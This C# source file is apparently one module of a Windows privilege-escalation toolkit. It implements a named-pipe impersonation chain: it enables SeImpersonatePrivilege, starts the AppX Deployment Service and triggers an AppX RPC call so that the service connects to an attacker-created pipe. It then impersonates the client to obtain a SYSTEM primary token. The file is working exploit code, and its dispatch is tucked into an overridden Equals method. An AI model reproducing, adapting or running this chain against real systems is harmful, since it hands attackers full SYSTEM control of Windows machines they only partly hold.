using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Threading;

public sealed class NoOnePrivChain
{
    private const string ChainId = "priv.chain.appx";
    private static readonly Guid AppxInterfaceId = new Guid("ae2dc901-312d-41df-8b79-e835e63db874");

    private ChainPipe _pipe;
    private Thread _trigger;
    private int _rpcStatus;
    private string _rpcError = "";

    public override bool Equals(object obj)
    {
        object[] context = obj as object[];
        if (context == null || context.Length == 0) return false;
        string action = context[0] as string;
        if (action == "info") return ChainProtocol.Info(obj, ChainId, 0, 0, "standard", 40, "appxrpc");
        if (action == "run") return ChainProtocol.Finish(obj, Run);
        if (action == "close")
        {
            Close();
            return true;
        }
        return false;
    }

    public override int GetHashCode()
    {
        return 0x41505058;
    }

    private ChainProtocol.RunResult Run(int timeoutMs, Dictionary<string, object> output)
    {
        Close();
        DateTime started = DateTime.UtcNow;
        ChainProtocol.RunResult result = new ChainProtocol.RunResult();
        result.Technique = "appxrpc";
        if (!ChainNative.EnablePrivilege("SeImpersonatePrivilege"))
        {
            result.ErrorCode = "no_impersonation_privilege";
            result.ErrorMessage = "SeImpersonatePrivilege is unavailable";
            return result;
        }
        if (IntPtr.Size != 8)
        {
            result.ErrorCode = "appx_unsupported_architecture";
            result.ErrorMessage = "AppX RPC elevation requires a 64-bit process";
            return result;
        }

        int build = ChainNative.WindowsBuildNumber();
        AppxDiscovery discovery = AppxCatalog.Discover();
        if (!discovery.Found)
        {
            result.ErrorCode = discovery.ErrorCode;
            result.ErrorMessage = discovery.ErrorMessage;
            if (discovery.ErrorCode == AppxCatalog.UnsupportedBuildCode)
            {
                result.ErrorMessage += " on Windows build " + build;
            }
            return result;
        }
        int serviceTimeoutMs = Math.Min(3000, Math.Max(500, timeoutMs / 2));
        string serviceError;
        if (!ChainNative.EnsureServiceRunning("AppXSvc", serviceTimeoutMs, out serviceError))
        {
            result.ErrorCode = "appx_service_unavailable";
            result.ErrorMessage = "AppX Deployment Service is unavailable: " + serviceError;
            return result;
        }

        string token = Guid.NewGuid().ToString("N");
        string pipeName = @"\\.\pipe\appxsvc-rpc-" + token;
        string rpcPath = @"\\localhost\pipe\appxsvc-rpc-" + token;
        _rpcStatus = 0;
        _rpcError = "";
        try
        {
            _pipe = new ChainPipe(pipeName, new string[0]);
            _pipe.BeginConnect();
            AppxProcedure procedure = discovery.Procedure;
            _trigger = new Thread(delegate(object state) { TriggerRpc(rpcPath, procedure); });
            _trigger.IsBackground = true;
            _trigger.Start();

            int elapsedMs = (int)(DateTime.UtcNow - started).TotalMilliseconds;
            int remainingMs = Math.Max(500, timeoutMs - elapsedMs);
            int connectTimeout = Math.Min(remainingMs, 6000);
            bool connected = ChainProtocol.WaitForClient(_pipe, _trigger, connectTimeout, delegate { return !string.IsNullOrEmpty(_rpcError); });
            if (!connected)
            {
                Close();
                if (!string.IsNullOrEmpty(_rpcError))
                {
                    result.ErrorCode = "appx_rpc_unavailable";
                    result.ErrorMessage = _rpcError;
                }
                else
                {
                    result.ErrorCode = "elevation_timeout";
                    result.ErrorMessage = "AppX RPC pipe connection timed out";
                }
                return result;
            }

            IntPtr primary = _pipe.ImpersonateAndDuplicatePrimary();
            Close();
            if (primary == IntPtr.Zero)
            {
                result.ErrorCode = "no_impersonation_privilege";
                result.ErrorMessage = "named pipe client impersonation failed";
                return result;
            }
            string sid;
            if (!ChainNative.IsSystemPrimaryToken(primary, out sid))
            {
                ChainNative.CloseHandle(primary);
                result.ErrorCode = "token_stale";
                result.ErrorMessage = "impersonated token is not a SYSTEM primary token";
                return result;
            }
            result.Token = primary;
            result.Identity = "NT AUTHORITY\\SYSTEM";
            return result;
        }
        catch (Exception ex)
        {
            Close();
            result.ErrorCode = "appx_rpc_unavailable";
            result.ErrorMessage = ex.Message;
            return result;
        }
    }

    private void TriggerRpc(string path, AppxProcedure procedure)
    {
        AppxRpc rpc = null;
        try
        {
            rpc = new AppxRpc(AppxInterfaceId, procedure);
            int status = rpc.BindAndResolve();
            if (status != 0)
            {
                _rpcError = "AppX RPC binding failed with status " + status;
                return;
            }
            _rpcStatus = rpc.Invoke(path);
            if (_rpcStatus != 0) _rpcError = "AppX RPC status " + _rpcStatus;
        }
        catch (Exception ex)
        {
            _rpcError = ex.GetType().Name + ": " + ex.Message;
        }
        finally
        {
            if (rpc != null) rpc.Dispose();
        }
    }

    private void Close()
    {
        if (_pipe != null)
        {
            _pipe.Dispose();
            _pipe = null;
        }
        ChainProtocol.TryJoin(_trigger, 800);
        _trigger = null;
    }
}
